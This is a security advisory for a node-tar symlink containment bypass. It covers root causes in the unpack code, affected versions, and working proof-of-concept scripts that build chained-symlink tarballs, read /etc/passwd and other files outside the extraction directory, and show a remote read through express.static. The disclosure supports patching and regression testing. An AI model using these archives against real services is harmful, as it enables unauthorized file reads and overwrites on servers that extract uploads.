---
id: "ghsa-3wwj-8j6r-q339"
title: "GHSA-3wwj-8j6r-q339: node-tar: Symlink containment bypass via chained symlinks lets tar.x() create links that resolve outside the extraction directory (regression since 7.5.5)"
aliases:
  - "GHSA-3wwj-8j6r-q339"
  - "CVE-2026-140250"
order: 79738797
ghsa:
  id: "GHSA-3wwj-8j6r-q339"
  severity: "HIGH"
  published: "2026-12-02T00:54:08Z"
  modified: "2026-12-02T00:54:08Z"
  ecosystems:
    - "npm"
  packages:
    - "tar"
  cwes:
    - "CWE-22"
    - "CWE-59"
---

# GHSA-3wwj-8j6r-q339: node-tar: Symlink containment bypass via chained symlinks lets tar.x() create links that resolve outside the extraction directory (regression since 7.5.5)

| Field | Value |
| --- | --- |
| Advisory | GHSA-3wwj-8j6r-q339 |
| Aliases | CVE-2026-140250 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:L/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html), [CWE-59](https://cwe.mitre.org/data/definitions/59.html) |
| Published | 2026-12-02T00:54:08Z |
| Modified | 2026-12-02T00:54:08Z |
| Reviewed by GitHub | 2026-12-02T00:54:08Z |
| Published by NVD | 2026-12-01T19:17:14Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | tar | introduced 7.5.5, fixed 8.0.0 |  |

## Details

##### Summary

With default options, `tar.x()` in `tar@7.5.22` (and every release since 7.5.5) extracts a symbolic link that resolves outside the extraction directory when the link target passes through another symlink from the same archive and then uses `..` — for example `sub/up -> ..` followed by `esc -> sub/up/..`. Both symlink-target checks collapse `..` lexically before considering symlinks, so the intermediate symlink is never seen, while the kernel resolves it before applying `..`. With enough nesting the extracted link resolves to `/`.

This breaks the README guarantee that "`Link` and `SymbolicLink` entries are not allowed to target locations outside of the extraction folder", and gives any application that later reads or writes extracted paths file read/write outside the extraction root (the same impact model as GHSA-9ppj-qmqm-q256). It is a regression of the containment added for GHSA-8qq5-rm4j-mr97 (7.5.3–7.5.4 reject the chain; 7.5.5–7.5.22 accept it), and it also bypasses the `[SYMLINK]` check added for GHSA-83g3-92jg-28cx. A self-contained PoC, measured version matrix, and a remote-read deployment example are below.

##### Details

##### Malicious archive

Three entries, no file contents needed:

```
sub/        Directory
sub/up      SymbolicLink -> ..          lexical: "sub/.."    = "."    (inside)
esc         SymbolicLink -> sub/up/..   lexical: "sub/up/.." = "sub"  (inside)
```

On disk, the kernel resolves `esc` as `sub/up` → `<cwd>`, then `..` → **parent of `<cwd>`**.

##### Root cause 1 — lexical escape check in `[STRIPABSOLUTEPATH]`

`src/unpack.ts:284-291` at v7.5.22 (`dist/commonjs/unpack.js:278-281`):

```ts
// Resolve linkpath relative to the entry's directory.
// `path.posix` is safe to use because we're operating on
// tar paths, not a filesystem.
const entryDir = path.posix.dirname(entry.path)
const resolved = path.posix.normalize(
  path.posix.join(entryDir, parts.join('/')),
)
// If the resolved path escapes (starts with ..), reject it
if (resolved.startsWith('../') || resolved === '..') {
```

For `esc`, `sub/up/..` normalizes to `sub`, so it passes. The comment's assumption ("tar paths, not a filesystem") does not hold once an earlier entry of the same archive has created `sub/up` as a real symlink on disk. This relaxation was introduced in **7.5.5** by e9a1ddb ("fix: do not prevent valid linkpaths within archive", PR #450). 7.5.3 and 7.5.4 rejected any `..` in a linkpath and are not affected.

##### Root cause 2 — the symlink-component check also runs after normalization in `[SYMLINK]`

`src/unpack.ts:640-650` (`dist/commonjs/unpack.js:551`):

```ts
[SYMLINK](entry: ReadEntry, done: () => void) {
  const parts = normalizeWindowsPath(
    path.relative(
      this.cwd,
      path.resolve(
        path.dirname(String(entry.absolute)),
        String(entry.linkpath),
      ),
    ),
  ).split('/')
  this[ENSURE_NO_SYMLINK](
```

`path.resolve` collapses `sub/up/..` to `sub`, so `[ENSURE_NO_SYMLINK]` (`src/unpack.ts:679-696`) only `lstat`s `sub` (a real directory) and never sees the symlink `sub/up`. This check was added by d18e4e1 ("do not write linkpaths through symlinks"), the fix for GHSA-83g3-92jg-28cx, and the same normalization bypasses it. Separately, `[ENSURE_NO_SYMLINK]` treats a missing component as safe (`if (er) return done()`), so even a walk over the raw components would depend on entry order.

##### Reaching any ancestor, up to `/`

With N nested directories:

```
d0/ … d0/…/dN-1/                Directory entries
d0/…/dN-1/up -> ../…/..         (N times "..")   lexical: "."   (inside)
root -> d0/…/dN-1/up/../…/..    (N times "..")   lexical: "."   (inside)
```

`root` resolves N levels above `<cwd>`, which is `/` once N is at least the depth of `<cwd>`. The PoC uses N = 12.

##### What node-tar still blocks

Writing a file entry or creating a hardlink *through* the escaping link from inside the same archive is rejected (`TAR_SYMLINK_ERROR: Cannot extract through symbolic link`). The impact appears when the application accesses paths under the extraction directory afterwards — the same model as GHSA-9ppj-qmqm-q256 ("Writing through the extracted symlink overwrites the outside file").

##### Affected versions (measured)

The PoC below was run against each version, installed with `--ignore-scripts`:

| Version | Control `esc -> ../` | Chain `esc -> sub/up/..` | Result |
| --- | --- | --- | --- |
| 6.2.1, 7.0.0, 7.4.3, 7.5.2 | created | escapes | Pre-GHSA-8qq5: no symlink-target containment (already public, not part of this report) |
| 7.5.3, 7.5.4 | rejected | rejected (`linkpath contains '..'`) | Not affected |
| 7.5.5, 7.5.6, 7.5.7, 7.5.8, 7.5.10, 7.5.11, 7.5.21, 7.5.22 | rejected | **escapes** | **Affected** |

##### Relation to published advisories

| Advisory | Relation |
| --- | --- |
| GHSA-8qq5-rm4j-mr97 (≤ 7.5.2) | Introduced symlink-target containment. This report is a regression of it from 7.5.5. |
| GHSA-83g3-92jg-28cx (≤ 7.5.7) | Used the same chain shape (`a/b/escape -> c/up/../..`) to route a hardlink. Hardlinks through the chain are now blocked, but the escaping symlink itself is still created, and the `[SYMLINK]` check added by that fix is bypassed. |
| GHSA-9ppj-qmqm-q256 (≤ 7.5.10) | Same impact (an extracted symlink resolving outside cwd, then a later write through it) via a different mechanism (drive-relative `C:..`). |
| GHSA-qffp-2rhf-9h96, GHSA-34x7-hfp2-rc4v | Hardlink-only escapes through other mechanisms. Unrelated to this path. |

##### Proof of concept

##### Environment used

- `tar@7.5.22` (npm `latest` on 2026-10-30; tarball sha256 `b792c2d1c7fc770910522ca1ffc29eee02ee38de4fa3a01e7832eb705879c6c6`, npm shasum `a696f998136e71487dc3f869a85bba2c67971ba9`)
- Node v22.23.4 in Docker `node:22-slim`, Linux kernel 6.18
- Extraction options: defaults (`tar.x({ file, cwd })`, no `preservePaths`, no `filter`)
- Not tested on macOS or Windows. macOS uses POSIX symlinks and should behave the same; on Windows, symlink creation usually requires extra privileges.

##### Files

Save both files below in an empty directory.

`repro.cjs` — builds the archives with tar's own `Header` class. No other dependencies. Everything is written under `./work`. It prints JSON and exits with code 1 when vulnerable.

```js
// node-tar chained-symlink containment bypass — self-contained reproduction.
// Usage: npm install tar@7.5.22 && node repro.cjs
// Everything is created under ./work (deleted and recreated per case); nothing outside it is written.
// Exit code: 1 if any extracted link resolves outside the extraction dir (VULNERABLE), 0 otherwise.
'use strict'
const fs = require('fs')
const path = require('path')
const { Header, x } = require('tar')

const WORK = path.resolve(__dirname, 'work')
const OUT = path.join(WORK, 'uploads', 'job-1', 'out')   // extraction dir, 3 levels below WORK
const OUTSIDE_CONFIG = path.join(WORK, 'uploads', 'job-1', 'config.json')   // parent of OUT
const OUTSIDE_SECRET = path.join(WORK, 'uploads', 'job-0-secret.txt')      // sibling job

function makeTar(file, entries) {
  const blocks = entries.map(e => {
    const b = Buffer.alloc(512)
    new Header({ mode: e.type === 'Directory' ? 0o755 : 0o644, mtime: new Date(0), ...e }).encode(b, 0)
    return b
  })
  fs.writeFileSync(file, Buffer.concat([...blocks, Buffer.alloc(1024)]))
}

function reset() {
  fs.rmSync(WORK, { recursive: true, force: true })
  fs.mkdirSync(OUT, { recursive: true })
  fs.writeFileSync(OUTSIDE_SECRET, 'OTHER-JOB-SECRET\n')
  fs.writeFileSync(OUTSIDE_CONFIG, '{"admin":false}\n')
}

function extract(name, entries) {
  reset()
  const file = path.join(WORK, name)
  makeTar(file, entries)
  const warnings = []
  x({ file, cwd: OUT, sync: true, onwarn: (code, msg) => warnings.push(`${code}: ${msg}`) })
  return warnings
}

// Kernel view of a link. Node's JS fs.realpathSync normalizes ".." lexically and would hide the escape.
function inspect(link) {
  let linkpath = null, realpath = null
  try { linkpath = fs.readlinkSync(link) } catch (e) { return { created: false } }
  try { realpath = fs.realpathSync.native(link) } catch (e) { realpath = e.code }
  const escapes = typeof realpath === 'string' && realpath !== OUT && !realpath.startsWith(OUT + path.sep)
  return { created: true, linkpath, realpath, escapes }
}
const tryRead = p => { try { return fs.readFileSync(p, 'utf8').split('\n')[0] } catch (e) { return 'ERR ' + e.code } }

const results = []

// 0. Control: a direct escaping symlink. Rejected by current versions.
let w = extract('control.tar', [{ path: 'esc', type: 'SymbolicLink', linkpath: '../' }])
results.push({ case: '0 control: esc -> ../', warnings: w, ...inspect(path.join(OUT, 'esc')) })

// 1. Two-link chain: every linkpath is lexically inside, the result is one level above OUT.
w = extract('chain1.tar', [
  { path: 'sub/', type: 'Directory' },
  { path: 'sub/up', type: 'SymbolicLink', linkpath: '..' },        // lexically "."
  { path: 'esc', type: 'SymbolicLink', linkpath: 'sub/up/..' },    // lexically "sub"
])
const esc = path.join(OUT, 'esc')
const r1 = { case: '1 chain: sub/up -> .., esc -> sub/up/..', warnings: w, ...inspect(esc) }
if (r1.escapes) {
  r1.read_OUT_esc_config_json = tryRead(path.join(esc, 'config.json'))
  fs.writeFileSync(path.join(esc, 'config.json'), '{"admin":true}\n')   // an application writing into OUT/esc/
  r1.outside_config_after_write = tryRead(OUTSIDE_CONFIG)
}
results.push(r1)

// 2. Deeper chain: N nested dirs let the link climb N levels; N >= depth of OUT reaches "/".
const N = Number(process.env.DEPTH || 12)
const dirs = Array.from({ length: N }, (_, i) => 'd' + i)
const ups = Array(N).fill('..').join('/')
const entries = []
for (let i = 1; i <= N; i++) entries.push({ path: dirs.slice(0, i).join('/') + '/', type: 'Directory' })
entries.push({ path: dirs.join('/') + '/up', type: 'SymbolicLink', linkpath: ups })                 // lexically "."
entries.push({ path: 'root', type: 'SymbolicLink', linkpath: dirs.join('/') + '/up/' + ups })       // lexically "."
w = extract('chainN.tar', entries)
const root = path.join(OUT, 'root')
const r2 = { case: `2 chain depth ${N}: root -> ${dirs.join('/')}/up/${ups}`, warnings: w, ...inspect(root) }
if (r2.escapes) {
  r2.read_OUT_root_etc_passwd = tryRead(path.join(root, 'etc', 'passwd'))
  r2.read_sibling_job_secret = tryRead(path.join(root, path.relative('/', OUTSIDE_SECRET)))
}
results.push(r2)

const vulnerable = results.some(r => r.escapes)
console.log(JSON.stringify({ node: process.version, tar: require('tar/package.json').version, platform: process.platform,
  verdict: vulnerable ? 'VULNERABLE' : 'NOT VULNERABLE', results }, null, 2))
process.exitCode = vulnerable ? 1 : 0
```

`run.sh` — optional isolated run in Docker (install with network, proof without network, as your own uid):

```sh
#!/bin/sh
# Isolated reproduction in Docker. Run from the directory containing repro.cjs.
# Step 1 installs tar without lifecycle scripts (needs network); step 2 runs the proof with networking off.
# Runs as your own uid so the bind mount is writable on Linux hosts.
set -e
VER="${TAR_VERSION:-7.5.22}"
U="$(id -u):$(id -g)"
docker run --rm --user "$U" -e HOME=/tmp -v "$PWD:/poc" -w /poc node:22-slim \
  sh -c "npm init -y >/dev/null && npm install --ignore-scripts --no-audit --no-fund tar@$VER >/dev/null"
docker run --rm --network none --user "$U" -e HOME=/tmp -v "$PWD:/poc" -w /poc node:22-slim node repro.cjs || true
```

##### Steps

Option A, in Docker:

```sh
sh run.sh                       # tests tar@7.5.22
TAR_VERSION=7.5.4 sh run.sh     # comparison: not affected
```

Option B, without Docker (Linux/macOS). This reads `/etc/passwd` through the extracted link and writes only under `./work`:

```sh
npm init -y && npm install --ignore-scripts tar@7.5.22
node repro.cjs; echo "exit=$?"
```

##### Output with tar@7.5.22

```json
{
  "node": "v22.23.4",
  "tar": "7.5.22",
  "platform": "linux",
  "verdict": "VULNERABLE",
  "results": [
    {
      "case": "0 control: esc -> ../",
      "warnings": [
        "TAR_ENTRY_ERROR: linkpath escapes extraction directory"
      ],
      "created": false
    },
    {
      "case": "1 chain: sub/up -> .., esc -> sub/up/..",
      "warnings": [],
      "created": true,
      "linkpath": "sub/up/..",
      "realpath": "/poc/work/uploads/job-1",
      "escapes": true,
      "read_OUT_esc_config_json": "{\"admin\":false}",
      "outside_config_after_write": "{\"admin\":true}"
    },
    {
      "case": "2 chain depth 12: root -> d0/d1/d2/d3/d4/d5/d6/d7/d8/d9/d10/d11/up/../../../../../../../../../../../..",
      "warnings": [],
      "created": true,
      "linkpath": "d0/d1/d2/d3/d4/d5/d6/d7/d8/d9/d10/d11/up/../../../../../../../../../../../..",
      "realpath": "/",
      "escapes": true,
      "read_OUT_root_etc_passwd": "root:x:0:0:root:/root:/bin/bash",
      "read_sibling_job_secret": "OTHER-JOB-SECRET"
    }
  ]
}
```

What it shows:
- **Case 0 (control):** a direct `../` link is rejected, so containment is working.
- **Case 1:** the chained link `esc` resolves to the parent of the extraction dir (`.../job-1`). Reading `out/esc/config.json` returns the parent's file, and writing to it changes the file outside the extraction dir.
- **Case 2:** the depth-12 chain resolves to `/`. `out/root/etc/passwd` and another job's file (`uploads/job-0-secret.txt`) are readable through it.

The outputs were identical across 3 consecutive runs, and the async API (`await tar.x({ file, cwd })`) gives the same result.

##### Output with tar@7.5.4 (comparison)

```json
{
  "node": "v22.23.4",
  "tar": "7.5.4",
  "platform": "linux",
  "verdict": "NOT VULNERABLE",
  "results": [
    {
      "case": "0 control: esc -> ../",
      "warnings": [
        "TAR_ENTRY_ERROR: linkpath contains '..'"
      ],
      "created": false
    },
    {
      "case": "1 chain: sub/up -> .., esc -> sub/up/..",
      "warnings": [
        "TAR_ENTRY_ERROR: linkpath contains '..'",
        "TAR_ENTRY_ERROR: linkpath contains '..'"
      ],
      "created": false
    },
    {
      "case": "2 chain depth 12: root -> d0/d1/d2/d3/d4/d5/d6/d7/d8/d9/d10/d11/up/../../../../../../../../../../../..",
      "warnings": [
        "TAR_ENTRY_ERROR: linkpath contains '..'",
        "TAR_ENTRY_ERROR: linkpath contains '..'"
      ],
      "created": false
    }
  ]
}
```

##### Expected (safe) behavior

The chained entries are rejected the same way as the control, with a `TAR_ENTRY_ERROR` warning, or are created so that they resolve inside `cwd`. The script then prints `"verdict": "NOT VULNERABLE"` and exits with code 0. It doubles as a regression check for a fix.

Note: Node's JS `fs.realpathSync` normalizes `..` lexically and reports an in-root path for `esc`. The PoC therefore uses `fs.realpathSync.native`, which returns the same result as `readlink -f`.

##### Deployment example: unauthenticated remote file read

A common pattern is a service that extracts an uploaded tarball into a per-user directory and serves it with `express.static` (defaults). The uploaded archive contains `index.html` plus the depth-12 chain named `assets`. The server listens on 127.0.0.1 only and exits after three requests.

`serve-demo.cjs`:

```js
// Deployment example: a service extracts an uploaded tarball with tar defaults and serves it with
// express.static. Usage: npm install tar@7.5.22 express@5 && node serve-demo.cjs
// Listens only on 127.0.0.1 and exits after three requests. Files are created under ./work-serve only.
'use strict'
const fs = require('fs')
const path = require('path')
const http = require('http')
const express = require('express')
const { Header, x } = require('tar')

const WORK = path.resolve(__dirname, 'work-serve')
const SITE = path.join(WORK, 'sites', 'user-123')
fs.rmSync(WORK, { recursive: true, force: true })
fs.mkdirSync(SITE, { recursive: true })

// Attacker-uploaded archive: a normal index.html plus a depth-12 chain named "assets".
const N = 12
const dirs = Array.from({ length: N }, (_, i) => 'd' + i)
const ups = Array(N).fill('..').join('/')
const entries = [{ path: 'index.html', type: 'File', body: 'hello\n' }]
for (let i = 1; i <= N; i++) entries.push({ path: dirs.slice(0, i).join('/') + '/', type: 'Directory' })
entries.push({ path: dirs.join('/') + '/up', type: 'SymbolicLink', linkpath: ups })
entries.push({ path: 'assets', type: 'SymbolicLink', linkpath: dirs.join('/') + '/up/' + ups })
const blocks = []
for (const e of entries) {
  const body = e.body ? Buffer.from(e.body) : null
  const h = Buffer.alloc(512)
  new Header({ path: e.path, type: e.type, linkpath: e.linkpath, size: body ? body.length : 0,
    mode: e.type === 'Directory' ? 0o755 : 0o644, mtime: new Date(0) }).encode(h, 0)
  blocks.push(h)
  if (body) blocks.push(Buffer.concat([body, Buffer.alloc(512 - (body.length % 512 || 512))]))
}
const upload = path.join(WORK, 'upload.tar')
fs.writeFileSync(upload, Buffer.concat([...blocks, Buffer.alloc(1024)]))

// Server side: default extraction options, default express.static.
x({ file: upload, cwd: SITE, sync: true })
const app = express()
app.use('/sites/user-123', express.static(SITE))
const server = app.listen(0, '127.0.0.1', async () => {
  const port = server.address().port
  const get = p => new Promise(resolve => http.get({ host: '127.0.0.1', port, path: p }, res => {
    let d = ''
    res.on('data', c => (d += c))
    res.on('end', () => resolve({ path: p, status: res.statusCode, first_line: d.split('\n')[0] }))
  }))
  const requests = []
  for (const p of ['/sites/user-123/index.html', '/sites/user-123/assets/etc/passwd', '/sites/user-123/assets/etc/hostname']) {
    requests.push(await get(p))
  }
  console.log(JSON.stringify({ tar: require('tar/package.json').version, express: require('express/package.json').version, requests }, null, 2))
  server.close()
})
```

Run:

```sh
npm init -y && npm install --ignore-scripts tar@7.5.22 express@5
node serve-demo.cjs
```

Output (Docker, `--network none`, loopback only):

```json
{
  "tar": "7.5.22",
  "express": "5.3.0",
  "requests": [
    {
      "path": "/sites/user-123/index.html",
      "status": 200,
      "first_line": "hello"
    },
    {
      "path": "/sites/user-123/assets/etc/passwd",
      "status": 200,
      "first_line": "root:x:0:0:root:/root:/bin/bash"
    },
    {
      "path": "/sites/user-123/assets/etc/hostname",
      "status": 200,
      "first_line": "edab13260d70"
    }
  ]
}
```

##### Impact

**Vulnerability type:** link following and path traversal in archive extraction (CWE-59, CWE-22). With default options, `tar.x()` creates a symlink inside the extraction directory that resolves outside it, up to `/`. This breaks the README's documented guarantee for `SymbolicLink` entries.

**Who is impacted:** applications that extract attacker-controlled tarballs with `tar` 7.5.5–7.5.22 using default options and then access paths under the extraction directory. Examples: serving extracted files (as in the `express.static` example), reading or post-processing them, writing results or configuration into the extracted tree, or copying files out while following links. The README promises that link targets stay inside the extraction folder, so applications reasonably rely on that instead of adding their own link filter.

**What an attacker gains:** read and write access to files outside the extraction root, with the privileges of the extracting process. This can include other users' uploads in a shared parent directory, application configuration, keys readable by the service account, and any writable file. Demonstrated above:
- reading `/etc/passwd` and another job's file
- overwriting a parent-directory config file
- an unauthenticated remote read over HTTP through `express.static`

**Not required:** `preservePaths`, special filesystems, race conditions, or Windows.

**Remediation idea (untested proposal):** accept a `SymbolicLink` linkpath only when every `..` segment comes before any other segment, i.e. only leading `../` segments, bounded by the entry's depth.
- `sub/up/..` is then rejected, while `../sibling/file` (the case PR #450 wanted to allow) stays valid.
- Each accepted link can only climb above its own real parent directory and never passes `..` through another link, so chains cannot leave `cwd`. The rule does not depend on entry order.
- `repro.cjs` above can serve as the regression test: it must print `NOT VULNERABLE`.

## References

- WEB: <https://github.com/isaacs/node-tar/security/advisories/GHSA-3wwj-8j6r-q339>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140250>
- WEB: <https://github.com/isaacs/node-tar/commit/23b368128b6cf7d4c26f2e302c0e4a82f70a6e3d>
- PACKAGE: <https://github.com/isaacs/node-tar>
- WEB: <https://github.com/isaacs/node-tar/releases/tag/v8.0.0>
